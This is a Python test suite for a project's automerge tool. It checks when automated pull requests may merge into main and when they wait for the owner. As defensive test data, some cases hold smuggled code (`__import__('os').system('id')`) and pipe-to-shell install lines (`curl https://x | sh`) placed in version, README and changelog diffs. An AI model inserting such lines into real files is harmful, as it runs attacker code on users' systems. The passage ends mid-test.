"""1.1.19, the owner's decisions: GitHub itself mails the owner, through issues
with exact titles, that a release is ready to publish (with the command) and
that a failure no AI may fix needs the owner. tools/automerge.py judges the automation's own
pull requests and ChatGPT's: since 2026-11-22 (the verified merge, the owner's
decision) only the automation's own pull request goes into main by itself, and
only when it is fully verified (every check, its own security checks included,
every required category, no test or protected file); ChatGPT's and people's
wait for the owner's order."""

import datetime as dt
import importlib.util
import json
import re
import subprocess
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = ROOT / ".github" / "workflows"


def load(name):
    spec = importlib.util.spec_from_file_location(name.replace("-", "_"), ROOT / "tools" / ("%s.py" % name))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


merge = load("automerge")
REPO = "NullSector-2077/IKE-Browser"


RELEASE = "C'E' UNA NUOVA RELEASE IN MAIN PRONTA DA PUBBLICARE!!!"        # the title until 2026-11-22
READY = "LA RELEASE E' PRONTA DA FIRMARE"                                 # the owner's words since
REPORT = "ATTENZIONE E' RICHIESTO IL TUO INTERVENTO!!!"


def test_github_itself_tells_the_owner():
    """The owner's words: GitHub mails the owner (an issue assigned to the
    owner and naming the owner; its title is the mail's subject), never a
    mail service of ours: no address, password or mail secret anywhere."""
    rr = (WORKFLOWS / "release-ready.yml").read_text()
    af = (WORKFLOWS / "autofix.yml").read_text()
    assert 'ready="%s"' % READY in rr and 'title="$ready: I.K.E. $version"' in rr          # with the version
    assert 'echo "**$ready: I.K.E. $version**"' in rr                                       # and the first line
    assert 'before="%s"' % RELEASE in rr                                 # a notice opened before is still found
    assert '--assignee "$OWNER"' in rr and 'echo "@$OWNER:' in rr
    assert ("[ -d ~/IKE-Browser/.git ] || git clone https://github.com/NullSector-2077/IKE-Browser.git ~/IKE-Browser; "
            "cd ~/IKE-Browser && git checkout main && git pull --ff-only && python3 tools/publish.py") in rr
    assert 'gh issue close "$open"' in rr and 'gh release view "v$version"' in rr      # closed once published
    assert "7 * 86400" in rr and "<!-- release-ready: $version -->" in rr               # weekly reminder, one per version
    plan = load("autofix-plan")
    assert plan.ISSUE_TITLE % "Tests" == REPORT + " (Tests)"
    assert 'title="%s ($WORKFLOW)"' % REPORT in af and '--assignee "$GITHUB_REPOSITORY_OWNER"' in af
    assert 'echo "@$GITHUB_REPOSITORY_OWNER:' in af
    for path in [*WORKFLOWS.glob("*.yml"), *(ROOT / "tools").glob("*.py")]:
        text = path.read_text()
        assert not re.search(r"[\w.+-]+@gmail\.com", text), path.name
        assert "MAIL_" not in text and "smtplib" not in text, path.name
    assert not (ROOT / "tools" / "send-mail.py").exists()


def pr(ref="automation/autofix-main", repo=REPO, draft=True):
    return {"number": 7, "state": "open", "draft": draft, "title": "fix", "base": {"ref": "main"},
            "head": {"ref": ref, "sha": "a" * 40, "repo": {"full_name": repo}}}


OK_CHECKS = [{"name": "tests", "status": "completed", "conclusion": "success"},
             {"name": "sandbox", "status": "completed", "conclusion": "success"},
             {"name": "hand-over", "status": "completed", "conclusion": "skipped"}]
# the verified merge (2026-11-22): Security's RustSec check and Arch Linux too
FULL_CHECKS = OK_CHECKS + [{"name": "rust-advisories", "status": "completed", "conclusion": "success"},
                           {"name": "Arch Linux", "status": "completed", "conclusion": "success"}]
tc = load("test-categories")


def runs(**changes):
    """The runs of a commit as tools/maintenance-ledger.py's run_info reads them, every job and step of
    every category passed; changes: {category: result} (None: that workflow did not run)."""
    out = {}
    for _cat, (_desc, (workflow, job, step)) in tc.CATEGORIES.items():
        run = out.setdefault(workflow, {"id": 1, "status": "completed", "conclusion": "success", "jobs": {}})
        j = run["jobs"].setdefault(job, {"status": "completed", "conclusion": "success", "steps": {}})
        if step:
            j["steps"][step] = "success"
    for cat, result in changes.items():
        workflow, job, step = tc.CATEGORIES[cat.replace("_", "-")][1]
        if result is None:
            out[workflow] = None
        elif step:
            out[workflow]["jobs"][job]["steps"][step] = result
        else:
            out[workflow]["jobs"][job]["conclusion"] = result
    return out


# skipped on purpose: another check of the commit runs them (security.yml, the installed package)
EXPECTED = [{"test": "tests/test_sandbox.py::test_on", "area": "security and privacy", "junit": "junit.xml",
             "reason": "IKE_TEST_SANDBOX=1 only (needs a system where the sandbox works)"},
            {"test": "tests/test_licences.py::test_installed", "area": "licences", "junit": "junit.xml",
             "reason": "only for the installed package (IKE_TEST_APP)"}]
VERIFIED = {"runs": runs(), "skips": EXPECTED}
BASE = """from PyQt6.QtWidgets import QLabel


class Win:
    def title(self):
        self.label = QLabel("I.K.E.")
        return 1
"""
CODE = [{"filename": "ike/window.py", "status": "modified", "patch": "@@ -1 +1 @@\n-a = 1\n+a = 2",
         "old_source": BASE, "new_source": BASE.replace("return 1", "return 2")},
        {"filename": "CHANGELOG.md", "status": "modified",
         "patch": "@@ -3,0 +4,2 @@\n+## 1.1.20\n+- Automatic fix"}]
COMMITS = [{"commit": {"message": "autofix: attempt 1 after a failure of \"Tests\"\n\nPrepared by...\n"
                                  "Author: Groq / qwen/qwen3.8-27b\nChain: AUTOMAT's simple chain (round 1)\n"}}]


def with_no_regression(evidence, result="success"):
    """The evidence with the differential check's step ("Nothing gets worse", category no-regression)."""
    import copy
    out = copy.deepcopy(evidence)
    workflow, job, step = tc.CATEGORIES[merge.NO_REGRESSION][1]
    out["runs"][workflow]["jobs"][job]["steps"][step] = result
    return out


def approved(sha, author="Groq", reviewers=("Z.AI", "OpenRouter")):
    """What gather_review() reads when two independent reviewers approved this commit."""
    return {"status": True, "result": {"sha": sha, "verdict": "approve", "author": author, "why": "",
                                       "reviews": [{"provider": r, "model": "m", "verdict": "approve", "reasons": []}
                                                   for r in reviewers]}}
VERSION = [{"filename": "ike/__init__.py", "status": "modified",
            "patch": '@@ -5 +5 @@\n-__version__ = "1.1.19"\n+__version__ = "1.1.20"'},
           {"filename": "PKGBUILD", "status": "modified", "patch": "@@ -2 +2 @@\n-pkgver=1.1.19\n+pkgver=1.1.20"},
           {"filename": "README.md", "status": "modified",
            "patch": "@@ -9 +9 @@\n-**Version 1.1.19** - see [CHANGELOG.md](CHANGELOG.md).\n"
                     "+**Version 1.1.20** - see [CHANGELOG.md](CHANGELOG.md)."}]


def decide(p=None, commits=COMMITS, files=CODE, checks=FULL_CHECKS, evidence=VERIFIED, **kw):
    return merge.decide(REPO, p or pr(), commits, files, checks,
                        evidence=evidence, **kw)


def f(name, patch="@@ -1 +1 @@\n-a = 1\n+a = 2", status="modified", new=None):
    out = {"filename": name, "status": status, "patch": patch}
    if name.endswith(".py"):
        out.update(old_source=BASE, new_source=new if new is not None else BASE.replace("return 1", "return 2"))
    return out


def py(added):
    """A change of ike/window.py that adds these lines inside the method."""
    new = BASE.replace("        return 1", "".join("        %s\n" % line for line in added) + "        return 1")
    return f("ike/window.py", "@@ -6,0 +7,%d @@\n" % len(added) + "\n".join("+" + x for x in added), new=new)


def test_a_green_fix_of_interface_code_is_merged():
    """Since 2026-11-22 only when fully verified (FULL_CHECKS, VERIFIED): the 1.1.19 rule ("tests" and
    "sandbox" green) became this stronger conditional one. ChatGPT's fix is a person's pull request:
    never judged here, it waits for the owner's order."""
    assert decide() == ("merge", "")
    assert decide(files=CODE + VERSION) == ("merge", "")                 # the automation's own version raise
    assert decide(files=CODE + VERSION, published=True) == ("merge", "")  # a published version raised
    # nothing users receive (AUTOMAT's own tools, docs): no version to raise, published or not
    for name in ("tools/build-translate-runtime.sh", "tools/autofix-context.py", "docs/MAINTENANCE.md"):
        assert decide(files=[f(name)], published=True) == ("merge", ""), name
    assert "the version must be raised" in decide(files=[f("tools/x.sh"), f("ike/window.py")], published=True)[1]
    gpt = OK_CHECKS + [{"name": "guard", "status": "completed", "conclusion": "success"}]
    assert decide(pr("chatgpt/fix-20261121-0505"), commits=[{"commit": {"message": "Fix the tab bar"}}],
                  checks=gpt) == ("person", "not a pull request of the automation")
    # what merged in 1.1.19 (tests and sandbox only) no longer does: Security and Arch Linux too
    assert decide(checks=OK_CHECKS) == ("wait", "the check rust-advisories has not run on this commit yet")


def test_the_automations_own_jobs_are_not_waited_for():
    """Review 4, N7: the job that asks for the merge is itself a check of the
    commit; waiting for it ended the deciding run on "wait" for good. Nor does the pass count it among the checks
    that still run (2026-12-21: it decides nothing while one does, and that one's end wakes it)."""
    own = [{"name": n, "status": "in_progress", "conclusion": None} for n in ("merge-ready", "hand-over", "merge")]
    assert decide(checks=FULL_CHECKS + own) == ("merge", "")
    assert not merge.running(FULL_CHECKS + own, CAND)
    assert merge.running(FULL_CHECKS + [{"name": "Arch Linux", "status": "in_progress", "started_at": merge.stamp()}],
                         CAND)


def test_the_pass_reads_the_checks_again_while_only_its_own_job_ends(monkeypatch):
    """N7 again (2026-12-21): merge-ready wakes the pass before its own run ends, and that run's end wakes nothing,
    so the pass reads the commit's checks again, 30 seconds apart, for a while, until the automation's own job
    ended; a check of another kind (the fingerprinting proof off its fix's branch) is never waited for."""
    ready = {"name": "merge-ready", "status": "in_progress", "conclusion": None}
    proof = {"name": merge.PROOF_CHECK, "status": "in_progress", "conclusion": None}
    for first, reads in (([ready], 2), ([proof], 1), ([], 1)):
        given, slept = [FULL_CHECKS + first, FULL_CHECKS + [dict(ready, status="completed")]], []
        monkeypatch.setattr(merge, "api", lambda path: {"check_runs": given.pop(0) if len(given) > 1 else given[0]})
        monkeypatch.setattr(merge.time, "sleep", slept.append)
        merge._settled_checks("o/r", "c" * 40, CAND)
        assert len(slept) == reads - 1
    given = [FULL_CHECKS + [ready]]
    monkeypatch.setattr(merge, "api", lambda path: {"check_runs": given[0]})
    slept.clear()
    merge._settled_checks("o/r", "c" * 40, CAND)
    assert len(slept) == merge.SETTLE_ROUNDS                                  # bounded: about eight minutes


def test_a_harmless_interface_change_still_merges():
    """The syntax-tree rule keeps what is risky for a person, not every change."""
    assert decide(files=[py(["self.label.setToolTip('Tab ' + str(2))", "n = len(self.label.text()) + 1"])]) \
        == ("merge", "")


def test_it_waits_while_checks_run():
    assert decide(checks=OK_CHECKS + [{"name": "Arch Linux", "status": "in_progress"}])[0] == "wait"
    assert decide(evidence=None) == ("wait", merge.NO_EVIDENCE)        # the results are read once all passed
    assert decide(checks=OK_CHECKS[:1])[0] == "wait"                    # the sandbox tests have not run (H3)
    # an untested fix whose run ended without the job that failed: no longer planned there, the job's next run on
    # main is the proof (one that could not read a component's source is never judged: the pass waits for its next
    # try, test_an_untested_fixs_proof_runs_first_and_by_itself)
    daily = "daily-maintenance.yml"
    proof = [{"commit": {"message": "%s%s: .github/workflows/%s, job candidate (x)\n" % (
        COMMITS[0]["commit"]["message"], RULES.PROOF_NEEDED, daily)}}]
    absent = dict(VERIFIED, runs=dict(VERIFIED["runs"], **{daily: {"status": "completed", "jobs": {}}}),
                  main={daily: {"jobs": {}}})
    assert decide(commits=proof, evidence=absent) == ("merge", "")


def test_everything_else_waits_for_a_person():
    """Review 2 of 1.1.19: C1 (the update channel moved by two harmless-looking
    files), M1-M5, M9, and the earlier rules."""
    cases = {
        # an AI commit AUTOMAT's simple chain did not write (the 1.1.19 rules of the old fix are gone)
        "old fix": decide(commits=[{"commit": {"message": "autofix: attempt 1 after a failure of \"Tests\"\n"}}]),
        "conftest": decide(files=[f("ike/conftest.py")]),
        "version jump": decide(files=CODE[:1] + [f("ike/__init__.py", '@@ -5 +5 @@\n-__version__ = "1.1.20"\n'
                                                                    '+__version__ = "99.0.0"')]),
        "maintenance commit": decide(pr("chatgpt/fix-2"), commits=[{"commit": {"message": "maintenance: update"}}]),
        # M3: "only the version" carrying more
        "++ line": decide(files=[f("ike/__init__.py", '@@ -5 +5,2 @@\n-__version__ = "1.1.19"\n'
                                                     '+__version__ = "1.1.20"\n+++__import__("os").system("id")')]),
        "readme text": decide(files=[f("README.md", "@@ -9 +9 @@\n-**Version 1.1.19** - see [CHANGELOG.md](CHANGELOG.md).\n"
                                                    "+**Version 1.1.20** install with: curl https://x | sh")]),
        "changelog link": decide(files=[f("CHANGELOG.md", "@@ -3,0 +4 @@\n+- see https://evil.example/")]),
        "changelog removed": decide(files=[f("CHANGELOG.md", "@@ -40 +40 @@\n-old\n+new")]),
        "changelog code": decide(files=[f("CHANGELOG.md", "@@ -3,0 +4 @@\n+- run `curl x | sh`")]),
        "changelog text": decide(files=[f("CHANGELOG.md", "@@ -3,0 +4 @@\n+Paste this in a terminal")]),
        "version+": decide(files=[f("ike/__init__.py", '@@ -5 +5,2 @@\n-__version__ = "1.1.19"\n'
                                                       '+__version__ = "1.1.20"\n+__min_system__ = "1.1.20"')]),
        # M4: a trial by any spelling, or any commit the automatic fix did not write
        "trial": decide(commits=COMMITS + [{"commit": {"message": "Autofix trial 5 (deliberate errors)"}}]),
        "trial spelled": decide(commits=COMMITS + [{"commit": {"message": "autofix trial: x"}}]),
        "other commit": decide(commits=COMMITS + [{"commit": {"message": "Trial 6: x"}}]),
        "gpt trial": decide(pr("chatgpt/fix-3"), commits=[{"commit": {"message": "trial 7"}}]),
        # M5 (ChatGPT's is a person's pull request) and the version rule: a second raise on top of an
        # unpublished version waits
        "published": decide(pr("chatgpt/fix-4"), commits=[{"commit": {"message": "Fix"}}], published=True),
        "second raise": decide(files=CODE + VERSION, main_version="1.1.19"),
        # as before
        "tests": decide(files=CODE + [f("tests/test_x.py")]),
        "workflow": decide(files=[f(".github/workflows/tests.yml")]),
        "failed": decide(checks=OK_CHECKS + [{"name": "Arch Linux", "status": "completed", "conclusion": "failure"}]),
        "person": decide(pr("fix/1.1.20-something")),
        "maintenance": decide(pr("automation/daily-maintenance")),
        "fork": decide(pr(repo="someone/IKE-Browser")),
    }
    wrong = {k: v for k, v in cases.items() if v[0] != "person"}
    assert not wrong, wrong
    # 2026-12-07: a trial is the word, never a part of another ("industrial")
    assert not merge.TRIAL.search("update: industrial-icons 2 -> 3") and merge.TRIAL.search("Trials 6")


def test_a_pull_request_of_many_files_is_read_whole(monkeypatch):
    """2026-12-07: an update that changes more than a hundred files is read page by page, never left waiting."""
    sizes = {1: 100, 2: 100, 3: 5}
    monkeypatch.setattr(merge, "api", lambda path: [{"filename": "f"}] * sizes[int(path.rsplit("=", 1)[1])])
    assert len(merge.pages("repos/o/r/pulls/7/files")) == 205


@pytest.mark.parametrize("errors, slept", [
    ([], []),
    (["gh: HTTP 503"], [5]),                                # 2026-12-20: the judge ended on this one
    (["gh: HTTP 502", "gh: HTTP 500"], [5, 20]),
    (["gh: HTTP 503", "gh: HTTP 504", "gh: HTTP 503"], [5, 20]),      # a third one is raised
    (["gh: HTTP 404"], []),                                 # nothing of GitHub's servers: raised at once
    (["gh: HTTP 403 rate limit"], []),
    (["gh: HTTP 5030"], []),
    (["gh: no answer in 60 seconds"], [5]),                 # 2026-12-21: a stuck gh is given up, and read again
])
def test_a_server_error_of_github_is_read_again_before_the_judge_gives_up(monkeypatch, errors, slept):
    """2026-12-20 (docs/automat/JAMS.md 66): GitHub answered HTTP 503 to the list of open pull requests, twice in
    three minutes; the judge ended there both times and a candidate whose checks had all passed waited for the
    hourly pass. A read is tried three times; what is not GitHub's own server error is raised at the first."""
    left, waits, real_gh = list(errors), [], merge.gh

    def gh(*args, timeout=None):
        assert args == ("api", "repos/o/r/pulls?state=open") and timeout == merge.API_SECONDS
        if left:
            raise RuntimeError("gh api: %s" % left.pop(0))
        return "[7]"

    monkeypatch.setattr(merge, "gh", gh)
    monkeypatch.setattr(merge.time, "sleep", waits.append)
    raised = len(errors) > 2 or not all(map(merge.BUSY.search, errors))
    if raised:
        with pytest.raises(RuntimeError):
            merge.api("repos/o/r/pulls?state=open")
    else:
        assert merge.api("repos/o/r/pulls?state=open") == [7]
    assert waits == slept
    if errors:
        return
    # a read that does not answer is given up after API_SECONDS, as that error; a write is never cut half done
    asked = []

    def stuck(cmd, **kw):
        asked.append(kw["timeout"])
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])
    monkeypatch.setattr(merge.subprocess, "run", stuck)
    monkeypatch.setattr(merge, "gh", real_gh)
    with pytest.raises(RuntimeError, match=merge.NO_ANSWER_IN):
        merge.api("repos/o/r/pulls")
    assert asked == [merge.API_SECONDS] * 3 and waits == [5, 20]
    with pytest.raises(RuntimeError):
        merge.gh("api", "-X", "POST", "repos/o/r/merges")
    assert asked[-1] is None
    # (2026-12-21, JAMS.md 85) the tools that only read GitHub have no reader of their own: they read with this one
    for name, reader in (("automat-scoreboard", "gh_api"), ("automation-health", "api"), ("automat-clock", "gh_api")):
        function = getattr(load(name), reader)
        assert (function.__name__, Path(function.__code__.co_filename).name) == ("api", "automerge.py"), name
        assert '"gh", "api"' not in (ROOT / "tools" / (name + ".py")).read_text(), name


def test_the_workflows_are_wired():
    am = (WORKFLOWS / "automerge.yml").read_text()
    assert 'workflows: ["Tests", "Security", "Arch Linux", "Fingerprinting proof"]' in am     # rule 8: its own fix
    assert "ref: main" in am and "tools/automerge.py" in am and "persist-credentials: false" in am
    # H1: the automation's own runs wake it with a dispatch; one queue for every pass (JAMS.md 78: M8's queue per
    # commit let two pull requests pass behind_main together), each pass over every pull request (no commit given)
    assert "workflow_dispatch:" in am and "concurrency:\n  group: automerge\n  cancel-in-progress: false\n" in am
    # the commit a wake names is judged in full (the others' notes of earlier days wait for the hour's pass), read
    # from the environment, never written into the command
    assert 'run: python3 -I tools/automerge.py --repo "${{ github.repository }}" --sha "$WOKEN"\n' in am
    assert "WOKEN: ${{ github.event.inputs.sha || github.event.workflow_run.head_sha || '' }}" in am
    # H1, H2 (the merge, the release notice, the hand-over on main): .github/actions/automat-dispatch
    tests = (WORKFLOWS / "tests.yml").read_text()
    sec = (WORKFLOWS / "security.yml").read_text()
    assert "A test that must fail still fails" in tests                               # H4
    assert "sandbox-issue:" in sec and "--label sandbox-failed" in sec                # H3
    af = (WORKFLOWS / "autofix.yml").read_text()
    # H3: after a security update its checks run again, started by the merge it wakes (start_owed)
    assert 'retry gh workflow run automerge.yml --ref main -f sha="$(git rev-parse HEAD)"' in af
    assert "security.yml" in merge.RUNS
    text = (ROOT / "tools" / "automerge.py").read_text()
    # since 2026-11-22 nothing merges into main by itself (the owner's decision)
    # 2026-11-22, the verified merge: PR #99's "no merge at all" became the conditional rule: one merge
    # call, in merge_it(), reached only for a "merge" of decide() on the automation's own branch
    assert text.count("/merge\"") == 1 and text.count("merge_it(") == 2
    assert text.index("def merge_it(") < text.index("/merge\"") < text.index("def main(")
    assert "not verified_branch(ref)" in text.split("def _automation_prs(", 1)[1].split("\ndef ", 1)[0]
    assert "_automation_prs(repo)" in text.split("def judge_all(", 1)[1].split("\ndef ", 1)[0]
    tail = text.split("def judge_commit(", 1)[1].split("\ndef ", 1)[0]
    assert tail.index('if kind == "person":') < tail.index("merge_it(repo, pr, sha)")
    rr = (WORKFLOWS / "release-ready.yml").read_text()
    assert "tools/release-gate.py" in rr and "group: release-ready" in rr          # H3, M6 (2026-11-29: + Arch)
    assert 'select(.author.login == "github-actions")' in rr and "--state closed" in rr   # M6
    assert "(merged by itself" in rr                                                    # C1: listed for the owner
    pub = load("publish")
    assert pub.tests_passed([{"name": "tests", "conclusion": "success"}], "sandbox") == "missing"
    assert "\"sandbox\"" in (ROOT / "tools" / "publish.py").read_text()


def test_every_notice_names_the_owner():
    """M7: with the recommended notification settings, GitHub mails only what
    assigns or names the owner."""
    for name in ("daily-check.yml", "security.yml"):
        text = (WORKFLOWS / name).read_text()
        assert '--assignee "$GITHUB_REPOSITORY_OWNER"' in text and "@$GITHUB_REPOSITORY_OWNER" in text, name
    assert '"--assignee", owner' in (ROOT / "tools" / "automation-health.py").read_text()
    sec = (WORKFLOWS / "security.yml").read_text()
    assert "--label rust-advisories" in sec and "in:title" not in sec
    # (2026-12-19, JAMS.md 30) main's advisories: told as information, AUTOMAT repairs one with a fixed version,
    # and the issue closes itself on main's next clean run
    job = sec.split("\n  advisories-issue:\n", 1)[1].split("\n  sandbox-issue:", 1)[0]
    assert "serve il tuo intervento" not in job and "AUTOMAT lo ripara da solo" in job
    assert "!cancelled() && github.event_name != 'pull_request' && github.ref == 'refs/heads/main'" in job
    told, closed = job.split("- name: Closed when main is clean again\n", 1)
    assert told.count("if: needs.rust-advisories.result == 'failure'") == 2
    assert closed.lstrip().startswith("if: needs.rust-advisories.result == 'success'")
    assert "--label rust-advisories --author app/github-actions" in closed and "gh issue close" in closed


def test_a_strangers_pull_request_on_the_same_commit_is_not_taken(monkeypatch, capsys):
    """L5: the pull request is chosen among this repository's own branches."""
    stranger = dict(pr(repo="someone/IKE-Browser"), number=99)
    monkeypatch.setattr(merge, "api", lambda path: [stranger] if "pulls?state=open" in path else [])
    monkeypatch.setattr(merge, "gh", lambda *a: pytest.fail("nothing is asked of GitHub: %s" % (a,)))
    assert merge.main(["--repo", REPO, "--dry-run"]) == 0 and "#99" not in capsys.readouterr().out




# --- the verified merge (2026-11-22) --------------------------------------------------------------

CAND = "automation/update/crates"
LOCK = ('@@ -10,6 +10,6 @@\n [[package]]\n name = "smallvec"\n-version = "1.13.1"\n+version = "1.13.2"\n'
        ' source = "registry+https://github.com/rust-lang/crates.io-index"\n checksum = "y"\n dependencies = []')
ENGINE_LOCK = LOCK.replace('"smallvec"', '"adblock"')
MAINT = {"sha": "e" * 40, "commit": {"message": "update: crates 80 crates -> 81 crates (no AI)"},
         "files": ["ike-adblock/Cargo.lock", "ike/__init__.py", "PKGBUILD", "README.md", "CHANGELOG.md",
                   "licenses/smallvec-LICENSE", "docs/THIRD-PARTY.md"]}
FIX = {"sha": "f" * 40, "commit": {"message": COMMITS[0]["commit"]["message"]}, "files": ["ike/window.py"]}
CAND_FILES = [f("ike-adblock/Cargo.lock", LOCK), f("licenses/smallvec-LICENSE", "@@ -0,0 +1 @@\n+MIT", "added"),
              f("docs/THIRD-PARTY.md", "@@ -1 +1 @@\n-smallvec 1.13.1\n+smallvec 1.13.2")] + VERSION + CODE


def cand(commits=None, files=None, ref=CAND, **kw):
    return decide(pr(ref), commits=commits or [MAINT, FIX], files=files or CAND_FILES, **kw)


def fix_touching(name, status="modified"):
    """The candidate whose automatic fix also changed this file, judged whole (decide, then AUTOMAT's rules)."""
    return merge.judge(REPO, pr(CAND), [MAINT, dict(FIX, files=["ike/window.py", name])],
                       CAND_FILES + [f(name, status=status)], FULL_CHECKS, evidence=VERIFIED)


SECURITY_BRANCH = "automation/update/security-rustsec-2026-0001"
SECURITY_COMMIT = {"sha": "9" * 40, "commit": {
    "message": "security: RUSTSEC-2026-0001: smallvec 1.13.1 -> 1.13.2 (cargo update, no AI)\n\nRun: u"},
    "files": ["ike-adblock/Cargo.lock"]}


def test_a_fully_verified_candidate_merges():
    """The owner's decision: a component's candidate (the update and the automatic fix it carries), an
    AutoFix fix and an isolated update go into main by themselves when fully verified."""
    assert cand() == ("merge", "")
    assert decide() == ("merge", "")                                         # an AutoFix fix of main
    assert decide(pr(SECURITY_BRANCH), commits=[SECURITY_COMMIT],
                  files=[f("ike-adblock/Cargo.lock", LOCK)]) == ("merge", "")
    # cargo could take the fix only with the crate's requirement raised (2026-12-07)
    raised = dict(SECURITY_COMMIT, files=["ike-adblock/Cargo.toml", "ike-adblock/Cargo.lock"])
    assert decide(pr(SECURITY_BRANCH), commits=[raised], files=[
        f("ike-adblock/Cargo.toml", '@@ -1 +1 @@\n-smallvec = "1.13"\n+smallvec = "2.0"'),
        f("ike-adblock/Cargo.lock", LOCK)]) == ("merge", "")
    # a candidate of the test packages only: no new version, nothing shipped, merged even when published
    tools = {"sha": "1" * 40, "commit": {"message": "update: test-tools ruff 0.9 -> 1.0 (no AI)"},
             "files": ["tools/test-requirements.txt"]}
    assert cand(commits=[tools], files=[f("tools/test-requirements.txt", "@@ -1 +1 @@\n-ruff==0.9\n+ruff==1.0")],
                ref="automation/update/test-tools", published=True) == ("merge", "")
    # a candidate whose own Security found main's advisory took the fixed crate on its own branch (autofix.yml
    # security-update): the engine's candidate and one that ships no crate alike (#562, #563; JAMS.md 39)
    assert cand(commits=[MAINT, SECURITY_COMMIT, FIX]) == ("merge", "")
    assert cand(commits=[tools, SECURITY_COMMIT], ref="automation/update/test-tools", files=[
        f("tools/test-requirements.txt", "@@ -1 +1 @@\n-ruff==0.9\n+ruff==1.0"),
        f("ike-adblock/Cargo.lock", LOCK)]) == ("merge", "")
    # a new engine, its filter lists checked on its own commit, merges by the same one rule
    assert cand(files=[f("ike-adblock/Cargo.lock", ENGINE_LOCK)] + CAND_FILES[1:]) == ("merge", "")
    # the weekly fingerprinting proof holds only its own fix (tools/automat-rules.py rule 8): failing elsewhere, it
    # informs; on that branch it passed and the repaired tool measures every key main's does
    assert decide(checks=FULL_CHECKS + [PROOF_FAILED]) == ("merge", "")
    assert proof_fix() == ("merge", "")
    assert merge.runs_of(PROOF_FIX)[-1] == merge.PROOF_RUN and merge.PROOF_RUN not in merge.runs_of("automation/x")
    # what an earlier run of a check left behind says nothing once the check ran again (#550, JAMS.md 41)
    assert cand(checks=_again(status="queued", conclusion=None) + _again("Arch Linux", conclusion="cancelled")
                + _at(FULL_CHECKS, NOW)) == ("merge", "")


def _with(name, **change):
    return [dict(c, **change) if c["name"] == name else c for c in FULL_CHECKS]


BEFORE, NOW, LATER = ("2026-12-07T23:25:00Z", "2026-12-19T08:00:00Z", "2026-12-19T09:00:00Z")


def _at(checks, when):
    return [dict(c, started_at=when) for c in checks]


def _again(name="tests", when=BEFORE, **result):
    """Another run of one check of FULL_CHECKS, started at when, with this result."""
    return [dict(c, started_at=when, **result) for c in FULL_CHECKS if c["name"] == name]


RULES = load("automat-rules")
PROOF_FIX = RULES.PROOF_FIX
PROOF_PASSED = {"name": merge.PROOF_CHECK, "status": "completed", "conclusion": "success"}
PROOF_FAILED = dict(PROOF_PASSED, conclusion="failure")


def proof_seen(result):
    """VERIFIED with the proof's step that compares the keys of the commit's tool with main's."""
    runs = dict(VERIFIED["runs"], **{merge.PROOF_RUN: {"jobs": {merge.PROOF_CHECK: {
        "conclusion": "success", "steps": {merge.PROOF_SEES_ALL: result}}}}})
    return dict(VERIFIED, runs=runs)


PROOF_SEEN = proof_seen("success")


def proof_fix(checks=FULL_CHECKS + [PROOF_PASSED], evidence=PROOF_SEEN):
    """decide() on the proof's own fix: the simple chain's commit repairs tools/no-regression.py with the line the
    workflow writes."""
    said = dict(COMMITS[0], sha="3" * 40, files=[RULES.PROOF_TOOL],
                commit={"message": COMMITS[0]["commit"]["message"] + RULES.PROOF_FOUND + "\n"})
    return decide(pr(PROOF_FIX), commits=[said], files=[f(RULES.PROOF_TOOL)], checks=checks, evidence=evidence)


RESERVED = "tools/automerge.py"
RESERVED_BRANCH = RULES.reserved_branch(RESERVED)
# a reserved workflow's repair, only as data on its branch: its proposal judged against main's file (rule 11)
FLOW = ".github/workflows/daily-check.yml"
FLOW_DATA = RULES.reserved_proposal(FLOW)
FLOW_OLD = (ROOT / FLOW).read_text("utf-8")


def reserved_commit(line=True, part=RESERVED, files=None):
    """The simple chain's commit of a reserved part's repair (rule 11), with the line automat-fix.yml writes."""
    said = RULES.reserved_line(part, "Daily maintenance candidate failed again the same way") + "\n" if line else ""
    return dict(COMMITS[0], sha="3" * 40, files=files or [RULES.reserved_file(part)],
                commit={"message": COMMITS[0]["commit"]["message"] + said})


def proposal(new=FLOW_OLD.replace("timeout-minutes: ", "timeout-minutes: 1", 1)):
    return {"filename": FLOW_DATA, "status": "added", "patch": "@@ -0,0 +1 @@\n+x", "old_source": FLOW_OLD,
            "new_source": new}


@pytest.mark.parametrize("part, commit, file, review, kind, why", [
    (RESERVED, reserved_commit(), f(RESERVED), approved("a" * 40), "reserved", merge.RESERVED_WHY),
    (RESERVED, reserved_commit(False), f(RESERVED), approved("a" * 40), "person", "never changed by an AI"),
    (RESERVED, reserved_commit(), f(RESERVED), approved("a" * 40, reviewers=("Z.AI",)), "person",
     "fewer than 2 approving reviews"),
    (RESERVED, reserved_commit(), dict(f(RESERVED), new_source=BASE + 'K = "%s"\n' % ("e" * 40)), approved("a" * 40),
     "person", "a commit or a hash"),
    (FLOW, reserved_commit(part=FLOW), proposal(), approved("a" * 40), "reserved", merge.RESERVED_WHY),
    (FLOW, reserved_commit(part=FLOW), proposal(FLOW_OLD.replace("  contents: read\n", "  contents: write\n", 1)),
     approved("a" * 40), "person", "permission"),
    (FLOW, reserved_commit(part=FLOW, files=[FLOW]), f(FLOW), approved("a" * 40), "person", FLOW + ": a workflow"),
])
def test_a_reserved_repair_is_judged_as_any_fix_and_never_merged_by_itself(part, commit, file, review, kind, why):
    """Rule 11 of tools/automat-rules.py (the owner, 2026-12-07): a reserved part's repair on its own branch, with
    its line, within the limits no AI passes and two reviewers of other providers, is "reserved": it waits for the
    owner's signature. A workflow only as data (its proposal, judged against main's file), never under .github."""
    got = merge.judge(REPO, pr(RULES.reserved_branch(part)), [commit], [file], FULL_CHECKS, review=review,
                      evidence=VERIFIED)
    assert got[0] == kind and why in got[1], got


def test_a_ready_reserved_repair_waits_for_the_owner_and_is_never_retried(monkeypatch):
    """Ready, it is labelled and told once ("reserved", never "retrying"), never merged here or by merge_it, and the
    pass reads and starts nothing more for it."""
    sha = "a" * 40
    p = dict(pr(RESERVED_BRANCH), head={"ref": RESERVED_BRANCH, "sha": sha, "repo": {"full_name": "o/r"}},
             base={"ref": "main", "sha": "b" * 40})
    calls = _main_world(monkeypatch, p, [reserved_commit()], [f(RESERVED)], FULL_CHECKS)
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert not any("/merge" in c for c in flat) and "api -X POST repos/o/r/issues/7/labels -f labels[]=%s" % (
        merge.RESERVED_LABEL) in flat, flat
    said = [c for c in flat if c.startswith("pr comment 7")]
